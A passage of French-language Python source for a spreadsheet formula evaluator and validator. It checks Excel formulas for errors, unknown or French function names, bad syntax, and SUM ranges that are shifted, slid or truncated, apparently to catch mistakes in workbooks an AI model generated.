        cle = (feuille.title, ligne, colonne)
        if cle in self.memo:
            memo = self.memo[cle]
            if isinstance(memo, Exception):
                raise memo
            return memo
        valeur = feuille.cell(row=ligne, column=colonne).value
        if isinstance(valeur, str) and valeur.startswith("=") and len(valeur) > 1:
            if cle in self.en_cours:
                raise _ErreurExcel("circulaire")
            self.en_cours.add(cle)
            try:
                valeur = self.formule(valeur, feuille)
                if isinstance(valeur, _Plage):
                    valeur = _scalaire(valeur)
            except (_ErreurExcel, _NonEvaluable) as erreur:
                self.memo[cle] = erreur
                raise
            finally:
                self.en_cours.discard(cle)
        self.memo[cle] = valeur
        return valeur

    def bornes(self, texte: str, feuille: Any) -> tuple[Any, int, int, int, int, bool]:
        """La feuille et les bornes d'une référence, sans rien évaluer.

        Une colonne ou une ligne entière s'arrête à la zone utilisée de la feuille."""
        if "!" in texte:
            nom, _, adresse = texte.rpartition("!")
            if nom.startswith("'") and nom.endswith("'"):
                nom = nom[1:-1].replace("''", "'")
            if nom not in self.classeur.sheetnames:
                raise _ErreurExcel("#REF!")
            feuille = self.classeur[nom]
        else:
            adresse = texte
        if adresse.upper() == "#REF!":
            raise _ErreurExcel("#REF!")
        try:
            col_min, lig_min, col_max, lig_max = range_boundaries(adresse.replace("$", ""))
        except (ValueError, TypeError):
            raise _NonEvaluable("nom défini") from None
        col_min = col_min or 1
        lig_min = lig_min or 1
        col_max = min(col_max or feuille.max_column, feuille.max_column)
        lig_max = min(lig_max or feuille.max_row, feuille.max_row)
        if (col_max - col_min + 1) * (lig_max - lig_min + 1) > 20000:
            raise _NonEvaluable("plage trop grande")
        return feuille, col_min, lig_min, col_max, lig_max, ":" in adresse

    def reference(self, texte: str, feuille: Any) -> Any:
        feuille, col_min, lig_min, col_max, lig_max, plage = self.bornes(texte, feuille)
        if not plage:
            return self.cellule(feuille, lig_min, col_min)
        return _Plage([
            [self._sans_erreur(feuille, ligne, colonne) for colonne in range(col_min, col_max + 1)]
            for ligne in range(lig_min, lig_max + 1)
        ])

    def _sans_erreur(self, feuille: Any, ligne: int, colonne: int) -> Any:
        return self.cellule(feuille, ligne, colonne)

    def formule(self, formule: str, feuille: Any) -> Any:
        return self.evaluer(_Analyseur(formule).arbre(), feuille)

    # Expressions
    def evaluer(self, noeud: Any, feuille: Any) -> Any:
        genre = noeud[0]
        if genre == "val":
            return noeud[1]
        if genre == "vide":
            return None
        if genre == "err":
            raise _ErreurExcel(noeud[1])
        if genre == "ref":
            return self.reference(noeud[1], feuille)
        if genre == "signe":
            n = _nombre(self.evaluer(noeud[2], feuille))
            return -n if noeud[1] == "-" else n
        if genre == "pct":
            return _nombre(self.evaluer(noeud[1], feuille)) / 100
        if genre == "op":
            return self._operation(noeud[1], noeud[2], noeud[3], feuille)
        if genre == "fn":
            return self._fonction(noeud[1], noeud[2], feuille)
        raise _NonEvaluable(genre)

    def _operation(self, op: str, gauche: Any, droite: Any, feuille: Any) -> Any:
        a = self.evaluer(gauche, feuille)
        b = self.evaluer(droite, feuille)
        if op == "&":
            return _texte_de(_scalaire(a)) + _texte_de(_scalaire(b))
        if op in ("=", "<>", "<", ">", "<=", ">="):
            x, y = _scalaire(a), _scalaire(b)
            if isinstance(x, str) or isinstance(y, str):
                x, y = _texte_de(x).lower(), _texte_de(y).lower()
            else:
                x, y = _nombre(x), _nombre(y)
            return {
                "=": x == y, "<>": x != y, "<": x < y,
                ">": x > y, "<=": x <= y, ">=": x >= y,
            }[op]
        x, y = _nombre(a), _nombre(b)
        if op == "+":
            return x + y
        if op == "-":
            return x - y
        if op == "*":
            return x * y
        if op == "/":
            if y == 0:
                raise _ErreurExcel("#DIV/0!")
            return x / y
        if op == "^":
            try:
                return math.pow(x, y)
            except (ValueError, OverflowError):
                raise _ErreurExcel("#NUM!") from None
        raise _NonEvaluable(op)

    def _valeurs_numeriques(self, arguments: list[Any], feuille: Any) -> list[float]:
        nombres: list[float] = []
        for argument in arguments:
            valeur = self.evaluer(argument, feuille)
            if isinstance(valeur, _Plage):
                nombres.extend(
                    float(v) for v in valeur.a_plat()
                    if isinstance(v, (int, float)) and not isinstance(v, bool)
                )
            elif valeur is not None:
                nombres.append(_nombre(valeur))
        return nombres

    def _plat(self, argument: Any, feuille: Any) -> list[Any]:
        valeur = self.evaluer(argument, feuille)
        return valeur.a_plat() if isinstance(valeur, _Plage) else [valeur]

    def _fonction(self, nom: str, arguments: list[Any], feuille: Any) -> Any:
        nom = nom.removeprefix("_XLFN.").removeprefix("_XLWS.")
        if nom == "IF":
            if not 1 <= len(arguments) <= 3:
                raise _NonEvaluable("SI")
            if _booleen(self.evaluer(arguments[0], feuille)):
                return self.evaluer(arguments[1], feuille) if len(arguments) > 1 else True
            return self.evaluer(arguments[2], feuille) if len(arguments) > 2 else False
        if nom in ("IFERROR", "IFNA"):
            try:
                return _scalaire(self.evaluer(arguments[0], feuille))
            except _ErreurExcel:
                return self.evaluer(arguments[1], feuille)
        if nom == "SUM":
            return sum(self._valeurs_numeriques(arguments, feuille))
        if nom == "PRODUCT":
            return math.prod(self._valeurs_numeriques(arguments, feuille))
        if nom == "AVERAGE":
            nombres = self._valeurs_numeriques(arguments, feuille)
            if not nombres:
                raise _ErreurExcel("#DIV/0!")
            return sum(nombres) / len(nombres)
        if nom in ("MIN", "MAX"):
            nombres = self._valeurs_numeriques(arguments, feuille)
            return (min if nom == "MIN" else max)(nombres) if nombres else 0.0
        if nom == "COUNT":
            return float(len(self._valeurs_numeriques(arguments, feuille)))
        if nom in ("COUNTA", "COUNTBLANK"):
            valeurs = [v for a in arguments for v in self._plat(a, feuille)]
            pleines = sum(1 for v in valeurs if v not in (None, ""))
            return float(pleines if nom == "COUNTA" else len(valeurs) - pleines)
        if nom in ("COUNTIF", "SUMIF", "AVERAGEIF"):
            # 0.92 (D-04) : une cellule en erreur ne compte que si sa ligne est retenue.
            plage = self._plat_tolerant(arguments[0], feuille)
            test = _critere(self.evaluer(arguments[1], feuille))
            if nom == "COUNTIF":
                return float(sum(1 for v in plage if not isinstance(v, _ErreurExcel) and test(v)))
            cibles = self._plat_tolerant(arguments[2], feuille) if len(arguments) > 2 else plage
            retenus = [
                float(_sans_erreur_retenue(c)) for v, c in zip(plage, cibles, strict=False)
                if not isinstance(v, _ErreurExcel) and test(v)
                and (isinstance(c, _ErreurExcel) or (isinstance(c, (int, float)) and not isinstance(c, bool)))
            ]
            if nom == "SUMIF":
                return sum(retenus)
            if not retenus:
                raise _ErreurExcel("#DIV/0!")
            return sum(retenus) / len(retenus)
        if nom in ("COUNTIFS", "SUMIFS", "AVERAGEIFS"):
            debut = 0 if nom == "COUNTIFS" else 1
            paires = arguments[debut:]
            if len(paires) % 2:
                raise _NonEvaluable(nom)
            plages = [self._plat_tolerant(paires[i], feuille) for i in range(0, len(paires), 2)]
            tests = [_critere(self.evaluer(paires[i + 1], feuille)) for i in range(0, len(paires), 2)]
            taille = min(len(p) for p in plages)
            gardes = [i for i in range(taille) if all(
                not isinstance(p[i], _ErreurExcel) and t(p[i]) for p, t in zip(plages, tests, strict=False))]
            if nom == "COUNTIFS":
                return float(len(gardes))
            cibles = self._plat_tolerant(arguments[0], feuille)
            retenus = [
                float(_sans_erreur_retenue(cibles[i])) for i in gardes
                if i < len(cibles) and (isinstance(cibles[i], _ErreurExcel)
                                        or (isinstance(cibles[i], (int, float)) and not isinstance(cibles[i], bool)))
            ]
            if nom == "SUMIFS":
                return sum(retenus)
            if not retenus:
                raise _ErreurExcel("#DIV/0!")
            return sum(retenus) / len(retenus)
        if nom in ("MAXIFS", "MINIFS"):
            # 0.92 (D-04) : sans correspondance, le tableur rend 0.
            paires = arguments[1:]
            if len(paires) % 2 or not paires:
                raise _NonEvaluable(nom)
            plages = [self._plat_tolerant(paires[i], feuille) for i in range(0, len(paires), 2)]
            tests = [_critere(self.evaluer(paires[i + 1], feuille)) for i in range(0, len(paires), 2)]
            cibles = self._plat_tolerant(arguments[0], feuille)
            taille = min(len(cibles), *(len(p) for p in plages))
            retenus = [n for i in range(taille)
                       if all(not isinstance(p[i], _ErreurExcel) and t(p[i]) for p, t in zip(plages, tests, strict=False))
                       if (n := _comme_nombre(_sans_erreur_retenue(cibles[i]))) is not None]
            return (max if nom == "MAXIFS" else min)(retenus) if retenus else 0.0
        if nom == "DATE" and len(arguments) == 3:
            return self._date(*(int(_nombre(self.evaluer(a, feuille))) for a in arguments))
        if nom == "MATCH" and len(arguments) in (2, 3):
            return self._match(arguments, feuille)
        if nom == "INDEX" and len(arguments) in (2, 3):
            return self._index(arguments, feuille)
        if nom == "SUMPRODUCT":
            plages = [self._plat(a, feuille) for a in arguments]
            if len({len(p) for p in plages}) != 1:
                raise _ErreurExcel("#VALUE!")
            total = 0.0
            for termes in zip(*plages, strict=False):
                produit = 1.0
                for t in termes:
                    produit *= float(t) if isinstance(t, (int, float)) and not isinstance(t, bool) else 0.0
                total += produit
            return total
        if nom in ("ROUND", "ROUNDUP", "ROUNDDOWN"):
            n = _nombre(self.evaluer(arguments[0], feuille))
            chiffres = int(_nombre(self.evaluer(arguments[1], feuille))) if len(arguments) > 1 else 0
            facteur = 10 ** chiffres
            if nom == "ROUND":
                return math.floor(abs(n) * facteur + 0.5) / facteur * (1 if n >= 0 else -1)
            arrondi = math.ceil if nom == "ROUNDUP" else math.floor
            return arrondi(abs(n) * facteur) / facteur * (1 if n >= 0 else -1)
        if nom in ("ABS", "INT", "SQRT"):
            n = _nombre(self.evaluer(arguments[0], feuille))
            if nom == "ABS":
                return abs(n)
            if nom == "INT":
                return float(math.floor(n))
            if n < 0:
                raise _ErreurExcel("#NUM!")
            return math.sqrt(n)
        if nom == "MOD":
            n = _nombre(self.evaluer(arguments[0], feuille))
            d = _nombre(self.evaluer(arguments[1], feuille))
            if d == 0:
                raise _ErreurExcel("#DIV/0!")
            return n - d * math.floor(n / d)
        if nom == "POWER":
            return self._operation("^", arguments[0], arguments[1], feuille)
        if nom in ("AND", "OR"):
            valeurs = [
                v for a in arguments for v in self._plat(a, feuille) if v is not None
            ]
            booleens = [_booleen(v) for v in valeurs]
            if not booleens:
                raise _ErreurExcel("#VALUE!")
            return all(booleens) if nom == "AND" else any(booleens)
        if nom == "NOT":
            return not _booleen(self.evaluer(arguments[0], feuille))
        if nom in ("CONCATENATE", "CONCAT"):
            return "".join(_texte_de(v) for a in arguments for v in self._plat(a, feuille))
        if nom in ("LEN", "UPPER", "LOWER", "TRIM"):
            texte = _texte_de(_scalaire(self.evaluer(arguments[0], feuille)))
            return {
                "LEN": float(len(texte)), "UPPER": texte.upper(),
                "LOWER": texte.lower(), "TRIM": " ".join(texte.split()),
            }[nom]
        if nom in ("EDATE", "EOMONTH") and len(arguments) == 2:
            # Même quand la durée reste inconnue, détecter les erreurs de
            # la durée (division par zéro, référence circulaire…) et de la date.
            duree = None
            with contextlib.suppress(_NonEvaluable):
                duree = _comme_nombre(_scalaire(self.evaluer(arguments[1], feuille)))
            depart = _scalaire(self.evaluer(arguments[0], feuille))
            if texte_incompatible_avec_une_date(depart):
                raise _ErreurExcel("#VALUE!")
            serie = _comme_nombre(depart)
            if duree is not None and serie is not None:
                return self._mois_decale(serie, int(duree), fin=nom == "EOMONTH")
        if nom in ("TODAY", "NOW"):
            return 46000.0
        if nom in ("TRUE", "FALSE"):
            return nom == "TRUE"
        raise _NonEvaluable(nom)

    @staticmethod
    def _mois_decale(serie: float, mois: int, *, fin: bool) -> float:
        """MOIS.DECALER et FIN.MOIS : le 31 janvier plus un mois donne le dernier jour de février."""
        try:
            depart = _ORIGINE_DES_DATES + timedelta(days=int(serie))
            rang = depart.year * 12 + depart.month - 1 + mois
            premier = date(rang // 12, rang % 12 + 1, 1)
            dernier = (premier + timedelta(days=31)).replace(day=1) - timedelta(days=1)
        except (OverflowError, ValueError) as erreur:
            raise _ErreurExcel("#NUM!") from erreur
        return _serie_de_date(dernier if fin else premier.replace(day=min(depart.day, dernier.day)))

    # 0.92 (vague de personas du 16/12, D-04) : les recherches de dates.
    @staticmethod
    def _date(annee: int, mois: int, jour: int) -> float:
        if 0 <= annee < 1900:
            annee += 1900
        annee_finale, mois_final = divmod(annee * 12 + mois - 1, 12)
        if not 1900 <= annee_finale <= 9999:
            raise _ErreurExcel("#NUM!")
        return float((date(annee_finale, mois_final + 1, 1) - _ORIGINE_DES_DATES).days + jour - 1)

    def _cellules_tolerantes(self, argument: Any, feuille: Any) -> list[list[Any]]:
        """Les valeurs d'une plage où une cellule en erreur ne trouve rien (sans tout faire échouer)."""
        if argument[0] != "ref":
            valeur = self.evaluer(argument, feuille)
            return valeur.valeurs if isinstance(valeur, _Plage) else [[valeur]]
        cible, col_min, lig_min, col_max, lig_max, _ = self.bornes(argument[1], feuille)
        lignes: list[list[Any]] = []
        for ligne in range(lig_min, lig_max + 1):
            rangee: list[Any] = []
            for colonne in range(col_min, col_max + 1):
                try:
                    rangee.append(self.cellule(cible, ligne, colonne))
                except _ErreurExcel as erreur:
                    if erreur.code == "circulaire":
                        raise  # une boucle reste une boucle, retenue ou non
                    rangee.append(erreur)
            lignes.append(rangee)
        return lignes

    def _plat_tolerant(self, argument: Any, feuille: Any) -> list[Any]:
        return [v for ligne in self._cellules_tolerantes(argument, feuille) for v in ligne]

    def _match(self, arguments: list[Any], feuille: Any) -> float:
        cherche = _scalaire(self.evaluer(arguments[0], feuille))
        genre = int(_nombre(self.evaluer(arguments[2], feuille))) if len(arguments) > 2 else 1
        lignes = self._cellules_tolerantes(arguments[1], feuille)
        if len(lignes) != 1 and any(len(r) != 1 for r in lignes):
            raise _ErreurExcel("#N/A")
        valeurs = lignes[0] if len(lignes) == 1 else [r[0] for r in lignes]
        nombre = _comme_nombre(cherche)
        if genre == 0:
            if nombre is not None:
                for position, v in enumerate(valeurs, start=1):
                    if _comme_nombre(v) == nombre:
                        return float(position)
            elif isinstance(cherche, str):
                motif = cherche.lower()
                for position, v in enumerate(valeurs, start=1):
                    if isinstance(v, str) and fnmatch.fnmatchcase(v.lower(), motif):
                        return float(position)
            else:
                raise _NonEvaluable("MATCH")
            raise _ErreurExcel("#N/A")
        if nombre is None:
            raise _NonEvaluable("MATCH approché sur un texte")
        # Recherche approchée sur une plage triée : la dernière valeur du même
        # genre qui ne dépasse pas (genre 1) ou n'est pas sous (genre -1) la cible.
        trouve = None
        for position, v in enumerate(valeurs, start=1):
            n = _comme_nombre(v)
            if n is not None and (n <= nombre if genre > 0 else n >= nombre):
                trouve = position
        if trouve is None:
            raise _ErreurExcel("#N/A")
        return float(trouve)

    def _index(self, arguments: list[Any], feuille: Any) -> Any:
        ligne = int(_nombre(self.evaluer(arguments[1], feuille)))
        colonne = int(_nombre(self.evaluer(arguments[2], feuille))) if len(arguments) > 2 else None
        if arguments[0][0] != "ref":
            raise _NonEvaluable("INDEX sur un calcul")
        cible, col_min, lig_min, col_max, lig_max, _ = self.bornes(arguments[0][1], feuille)
        hauteur, largeur = lig_max - lig_min + 1, col_max - col_min + 1
        if colonne is None:
            if largeur == 1:
                colonne = 1
            elif hauteur == 1:
                ligne, colonne = 1, ligne
            else:
                raise _NonEvaluable("INDEX sans colonne")
        if ligne < 1 or colonne < 1:
            raise _NonEvaluable("INDEX sur une ligne ou une colonne entière")
        adresse = arguments[0][1].rpartition("!")[2].replace("$", "")
        _, _, col_declaree, lig_declaree = range_boundaries(adresse)
        if ligne > (lig_declaree or 1048576) - lig_min + 1 or colonne > (col_declaree or 16384) - col_min + 1:
            raise _ErreurExcel("#REF!")
        if ligne > hauteur or colonne > largeur:
            return None  # au-delà de la zone utilisée : une cellule vide
        return self.cellule(cible, lig_min + ligne - 1, col_min + colonne - 1)


def _fonctions_de(formule: str) -> list[str]:
    return [m.group(1) for m in _NOM_DE_FONCTION.finditer(_code(formule))]


def _noms_inconnus(formule: str, noms_definis: set[str]) -> list[str]:
    """Opérandes qui ne sont ni une référence ni un nom défini (#NOM?)."""
    inconnus: list[str] = []
    try:
        jetons = Tokenizer(formule).items
    except Exception:  # noqa: BLE001 - la formule illisible est signalée ailleurs
        return inconnus
    for jeton in jetons:
        if jeton.type != Token.OPERAND or jeton.subtype != Token.RANGE:
            continue
        adresse = jeton.value.rpartition("!")[2].replace("$", "")
        if adresse.upper() == "#REF!" or adresse.upper() in noms_definis:
            continue
        try:
            range_boundaries(adresse)
        except (ValueError, TypeError):
            inconnus.append(jeton.value)
    return inconnus


_APPEL_RE = re.compile(rf"\b({'|'.join(_ARITE)})\(", re.IGNORECASE)


def formule_refusee(formule: str) -> str:
    """Le nombre d'arguments qu'Excel n'accepte pas ; il refuserait d'ouvrir le fichier. Vide : rien à redire."""
    code = _code(formule)
    for appel in _APPEL_RE.finditer(code):
        nom, combien = appel.group(1).upper(), _arguments_de(code, appel.end() - 1)
        au_moins, au_plus = _ARITE[nom]
        if nom.startswith("ROUND") and combien != 2:
            return f"{nom} attend deux arguments (nombre, décimales)"
        if combien > au_plus:
            return f"{nom} attend {au_plus} argument{'s' if au_plus > 1 else ''} au plus, elle en a {combien} : écris les décimales avec un point (1.2, pas 1,2)"
    return ""


def remettre_l_ecriture(formule: str) -> str:
    """« ==B2+B3 », « =B2×C2 », « =SUM(B2:B5 » : une seule lecture possible, celle-là s'écrit."""
    segments = _segments("=" + formule.lstrip("= "))
    code = "".join(re.sub(r"(?<=[\d)])\s+[xX]\s+(?=[A-Za-z$(\d])", "*", t.translate(_SIGNES_DE_CALCUL)) if est_code else t for t, est_code in segments)
    ouvertes = _code(code).count("(")
    manque = ouvertes - _code(code).count(")")
    if manque == ouvertes == 1 and not re.search(r"[-+*/^&=<>(,;:]\s*$", code):
        return code + ")"  # « =IF(SUM(B2:B5>10,1,2) » : la parenthèse oubliée peut être ailleurs, le modèle la remet.
    while manque < 0 and code.endswith(")"):
        code, manque = code[:-1], manque + 1
    return code


_SIGNES_DE_CALCUL = str.maketrans({"×": "*", "÷": "/", "\u2212": "-", "\u2013": "-", "\u00a0": " ", "\u202f": " ", "“": '"', "”": '"'})


def mal_ecrite(formule: str) -> bool:
    """Une parenthèse, un guillemet ou un opérateur de trop : Excel n'ouvre pas un classeur qui porte cette formule, il propose de
    le réparer et retire le calcul. Le fichier était annoncé créé (0.94)."""
    try:
        jetons = Tokenizer(formule).items
    except Exception:  # noqa: BLE001 - un texte jamais fermé
        return True
    jetons = [j for j in jetons if j.type != Token.WSPACE]
    ouverts: list[str] = []
    attend_une_valeur = True
    for rang, jeton in enumerate(jetons):
        ouvre = jeton.subtype == Token.OPEN and jeton.type in (Token.FUNC, Token.PAREN, Token.ARRAY, "ARRAYROW")
        if ouvre or jeton.type == Token.OPERAND:
            if not attend_une_valeur and not jeton.value.startswith(":"):
                return True  # « B2 B3 », « SUM(…)B2 » ; « INDEX(…):B5 » est une plage
            if ouvre:
                ouverts.append(jeton.type)
            attend_une_valeur = ouvre
        elif jeton.subtype == Token.CLOSE:
            vide = rang > 0 and (jetons[rang - 1].subtype == Token.OPEN or jetons[rang - 1].type == Token.SEP)
            if not ouverts or ouverts.pop() != jeton.type or (attend_une_valeur and not (vide and jeton.type == Token.FUNC)):
                return True
            attend_une_valeur = False
        elif jeton.type == Token.OP_IN:
            if attend_une_valeur:
                return True
            attend_une_valeur = True
        elif jeton.type == Token.SEP:
            if not ouverts:
                return True
            attend_une_valeur = True
        elif jeton.type == Token.OP_POST and attend_une_valeur:
            return True
    return bool(ouverts) or attend_une_valeur


def _erreurs_statiques(formule: str, noms_definis: set[str] | None = None) -> list[str]:
    erreurs: list[str] = []
    danger = formule_dangereuse(formule)
    if danger:
        erreurs.append(f"formule refusée ({danger})")
        return erreurs
    if correction := correction_de_formule(formule):
        return [correction]
    for nom in _noms_inconnus(formule, noms_definis or set()):
        erreurs.append(f"nom « {nom} » inconnu (#NOM?)")
    if ";" in re.sub(r"\{[^}]*\}", "", _code(formule)):
        erreurs.append("séparateur « ; » au lieu de la virgule")
    if motif := formule_refusee(formule):
        erreurs.append(motif)
    for nom in _fonctions_de(formule):
        majuscules = nom.upper()
        if majuscules.startswith("_XLFN."):
            continue
        if majuscules in FORMULAE:
            continue
        if majuscules in _PREFIXE_XLFN:
            erreurs.append(f"{majuscules} doit s'écrire _xlfn.{majuscules}")
            continue
        anglais = nom_anglais(nom)
        if anglais:
            erreurs.append(f"« {nom} » est le nom français de {anglais}, inconnu du fichier (#NOM?)")
        else:
            erreurs.append(f"fonction « {nom} » inconnue d'Excel (#NOM?)")
    if not erreurs and mal_ecrite(formule):
        erreurs.append("une parenthèse, un guillemet ou un opérateur manque ou est en trop")
    return erreurs


def _a_des_objets_graphiques(chemin: Path) -> bool:
    try:
        with zipfile.ZipFile(chemin) as archive:
            return any(
                nom.startswith(("xl/charts/", "xl/drawings/", "xl/media/"))
                for nom in archive.namelist()
            )
    except (zipfile.BadZipFile, OSError):
        return True


def valeurs_des_formules(classeur: Any) -> dict[tuple[str, int, int], Any]:
    """Valeur calculée de chaque formule d'un classeur ouvert : le nombre
    ou le texte, le code d'erreur, ou None si l'évaluateur ne sait pas."""
    evaluateur = _Evaluateur(classeur)
    valeurs: dict[tuple[str, int, int], Any] = {}
    for feuille in classeur.worksheets:
        for ligne in feuille.iter_rows():
            for cellule in ligne:
                valeur = cellule.value
                if not (isinstance(valeur, str) and valeur.startswith("=") and len(valeur) > 1):
                    continue
                cle = (feuille.title, cellule.row, cellule.column)
                try:
                    valeurs[cle] = evaluateur.cellule(feuille, cellule.row, cellule.column)
                except _ErreurExcel as erreur:
                    valeurs[cle] = f"erreur {erreur.code}"
                except Exception:  # noqa: BLE001 - non évaluable
                    valeurs[cle] = None
    return valeurs


def _source_ht_invalide(feuille: Any, cellule: Any, formule: str, ligne_entete: int) -> str:
    reference = _REFERENCE_DE_MONTANT_HT.fullmatch(formule)
    if reference is None:
        return ""
    lue = feuille[reference["adresse"].replace("$", "")]
    if lue.row != cellule.row:
        return ""
    produit = reference["gauche"] or reference["droite"]
    if lue.is_date:
        return "convertit une date en nombre" if produit else "recopie une date"
    entete_source = feuille.cell(row=ligne_entete, column=lue.column).value
    if (not produit and lue.data_type == "s" and isinstance(entete_source, str)
            and " ".join(entete_source.casefold().split()) in ENTETES_LIBELLE_FACTURE):
        return "recopie un libellé"
    return ""


# 0.92 (vague de personas du 16/12, rejeu de D-01) : trente relevés collés
# l'un sous l'autre, chacun avec sa ligne d'en-tête. Le modèle comptait une
# ligne de moins par relevé : =SUM(B35:B64) prenait l'en-tête du deuxième et
# laissait sa dernière ligne, et le total général additionnait la fin du
# dernier relevé. Toutes les valeurs étaient des nombres, rien n'était faux
# pour l'évaluateur.
_SOMME_D_UNE_COLONNE = re.compile(r"^=\s*SUM\(\s*\$?([A-Z]{1,3})\$?(\d+)\s*:\s*\$?\1\$?(\d+)\s*\)\s*$", re.IGNORECASE)


def _nombre_saisi(valeur: Any) -> bool:
    return isinstance(valeur, (int, float)) and not isinstance(valeur, bool)


def plage_decalee(feuille: Any, formule: str) -> str | None:
    """Une somme d'une colonne qui prend un en-tête ET coupe une série de nombres.

    Une plage qui commence sur l'en-tête de son tableau reste juste (le texte
    ne compte pas) ; une plage qui s'arrête au milieu d'une série peut être un
    sous-total voulu. Les deux ensemble disent une plage décalée d'un tableau.
    """
    trouve = _SOMME_D_UNE_COLONNE.match(formule.strip())
    if not trouve:
        return None
    colonne = column_index_from_string(trouve[1].upper())
    debut, fin = sorted((int(trouve[2]), int(trouve[3])))
    if fin - debut < 2 or fin > feuille.max_row + 1:
        return None

    def valeur(ligne: int) -> Any:
        return feuille.cell(row=ligne, column=colonne).value if ligne >= 1 else None

    entetes = [
        ligne for ligne in range(debut, fin + 1)
        if isinstance(valeur(ligne), str) and not valeur(ligne).startswith("=")
    ]
    if not entetes:
        return None
    coupe_debut = _nombre_saisi(valeur(debut)) and _nombre_saisi(valeur(debut - 1))
    coupe_fin = _nombre_saisi(valeur(fin)) and _nombre_saisi(valeur(fin + 1))
    if not (coupe_debut or coupe_fin):
        return None
    lettre = trouve[1].upper()
    oubliee = f"{lettre}{debut - 1}" if coupe_debut else f"{lettre}{fin + 1}"
    return (
        f"additionne une plage décalée : elle prend l'en-tête « {valeur(entetes[0])} » ({lettre}{entetes[0]}) "
        f"et laisse {oubliee}, une ligne du même tableau. Chaque tableau garde sa ligne d'en-tête : "
        "recompte les lignes de début et de fin de chaque plage."
    )


# 0.92.1 (vague de personas du 17/12, D-15) : le même récapitulatif de trente
# relevés, posé en bas de feuille, chaque somme glissée d'une ligne vers le
# bas : =SUM(B5:B34) pour des données en B4:B33. Le premier jour était
# oublié, la ligne vide d'après prise : aucun en-tête dans la plage, donc
# rien pour plage_decalee, et trente totaux faux annoncés justes.
_SOMME_D_UNE_PLAGE = re.compile(
    r"\bSUM\(\s*(?:(?:'((?:[^']|'')+)'|([^\W\d][\w.]*))!)?"
    r"\$?([A-Z]{1,3})\$?(\d+)\s*:\s*\$?([A-Z]{1,3})\$?(\d+)\s*\)",
    re.IGNORECASE,
)


def _cellule_vide(valeur: Any) -> bool:
    return valeur is None or (isinstance(valeur, str) and not valeur.strip())


def _glissement(feuille: Any, colonne: int, haut: int, bas: int) -> tuple[int, int] | None:
    """(première, dernière) ligne de la série que la plage haut:bas recouvre
    décalée en entier, ou None.

    Vers le bas : la plage part à l'intérieur d'une série de nombres saisis,
    va jusqu'à sa fin, puis prend autant de cellules vides qu'elle a laissé
    de lignes au début. Vers le haut, l'inverse. Une plage qui couvre la
    série, qui s'arrête en son milieu, ou qui ne prend pas exactement autant
    de vide qu'elle laisse de nombres, n'est pas visée.
    """
    if bas - haut < 2:
        return None

    def valeur(ligne: int) -> Any:
        return feuille.cell(row=ligne, column=colonne).value if ligne >= 1 else None

    if _nombre_saisi(valeur(haut)) and _nombre_saisi(valeur(haut - 1)):
        fin = haut
        while fin < bas and _nombre_saisi(valeur(fin + 1)):
            fin += 1
        pas = bas - fin
        if fin - haut < 1 or pas < 1 or not all(_cellule_vide(valeur(lig)) for lig in range(fin + 1, bas + 1)):
            return None
        if all(_nombre_saisi(valeur(lig)) for lig in range(haut - pas, haut)) and not _nombre_saisi(
            valeur(haut - pas - 1)
        ):
            return haut - pas, fin
        return None
    if _nombre_saisi(valeur(bas)) and _nombre_saisi(valeur(bas + 1)):
        debut = bas
        while debut > haut and _nombre_saisi(valeur(debut - 1)):
            debut -= 1
        pas = debut - haut
        if bas - debut < 1 or pas < 1 or not all(_cellule_vide(valeur(lig)) for lig in range(haut, debut)):
            return None
        if all(_nombre_saisi(valeur(lig)) for lig in range(bas + 1, bas + pas + 1)) and not _nombre_saisi(
            valeur(bas + pas + 1)
        ):
            return debut, bas + pas
        return None
    return None


def plage_glissee(classeur: Any, feuille: Any, formule: str) -> str | None:
    """Une somme dont la plage est une série de nombres décalée en entier.

    Chaque `SUM(Xa:Xb)` d'une seule colonne de la formule est lu, sur son
    onglet quand il est nommé. La phrase cite la plage écrite et la plage
    juste, pour la première, et compte les autres.
    """
    fautives: list[tuple[str, str, int, int, int, int]] = []
    for cite, nu, col1, debut, col2, fin in _SOMME_D_UNE_PLAGE.findall(formule):
        if col1.upper() != col2.upper():
            continue
        nom = cite.replace("''", "'") if cite else nu
        if nom and nom not in classeur.sheetnames:
            continue
        cible = classeur[nom] if nom else feuille
        haut, bas = sorted((int(debut), int(fin)))
        if bas > cible.max_row + 1:
            continue
        serie = _glissement(cible, column_index_from_string(col1.upper()), haut, bas)
        if serie:
            ou = f"'{nom}'!" if nom and not re.fullmatch(r"[^\W\d]\w*", nom) else (f"{nom}!" if nom else "")
            fautives.append((ou, col1.upper(), haut, bas, *serie))
    if not fautives:
        return None
    ou, lettre, haut, bas, premiere, derniere = fautives[0]
    if haut > premiere:
        laisse = f"{lettre}{premiere}" if haut - premiere == 1 else f"{lettre}{premiere} à {lettre}{haut - 1}"
        prend = f"{lettre}{derniere + 1}" if bas - derniere == 1 else f"{lettre}{derniere + 1} à {lettre}{bas}"
        sens = "vers le bas"
        detail = f"elle laisse {laisse}, le début du tableau, et prend {prend}, vide sous le tableau"
    else:
        laisse = f"{lettre}{derniere}" if derniere - bas == 1 else f"{lettre}{bas + 1} à {lettre}{derniere}"
        prend = f"{lettre}{haut}" if premiere - haut == 1 else f"{lettre}{haut} à {lettre}{premiere - 1}"
        sens = "vers le haut"
        detail = f"elle laisse {laisse}, la fin du tableau, et prend {prend}, vide au-dessus du tableau"
    phrase = (
        f"additionne une plage glissée {sens} : {ou}{lettre}{haut}:{lettre}{bas} au lieu de "
        f"{ou}{lettre}{premiere}:{lettre}{derniere} ; {detail}"
    )
    if len(fautives) > 1:
        phrase += f" ; et {len(fautives) - 1} autre(s) plage(s) de cette formule glissée(s) de même"
    return phrase + ". Écris chaque plage de la première à la dernière ligne de son tableau."


#: 0.92 (rejeu de D-04) : formules qui filtrent ou cherchent dans une série.
_A_CRITERES = re.compile(
    r"\b(?:_xlfn\.)?(?:SUMIFS?|AVERAGEIFS?|COUNTIFS?|MAXIFS|MINIFS|LOOKUP|MATCH|XMATCH|XLOOKUP|INDEX)\s*\(",
    re.IGNORECASE,
)
_PLAGE_D_UNE_COLONNE = re.compile(
    r"(?:(?:'((?:[^']|'')+)'|([^\W\d][\w.]*))!)?\$?([A-Z]{1,3})\$?(\d+):\$?([A-Z]{1,3})\$?(\d+)(?![\w(])",
)


def _saisi_en_serie(valeur: Any) -> bool:
    return _nombre_saisi(valeur) or isinstance(valeur, (date, datetime))


def plage_tronquee(classeur: Any, feuille: Any, formule: str) -> str | None:
    """Une plage qui part du haut d'une série et laisse sa seule dernière ligne.

    Kimi (rejeu de D-04) : un résumé mensuel en AVERAGEIFS, MAXIFS et LOOKUP
    sur Cours!$B$4:$B$66, quand la série va jusqu'à la ligne 67. Aucune
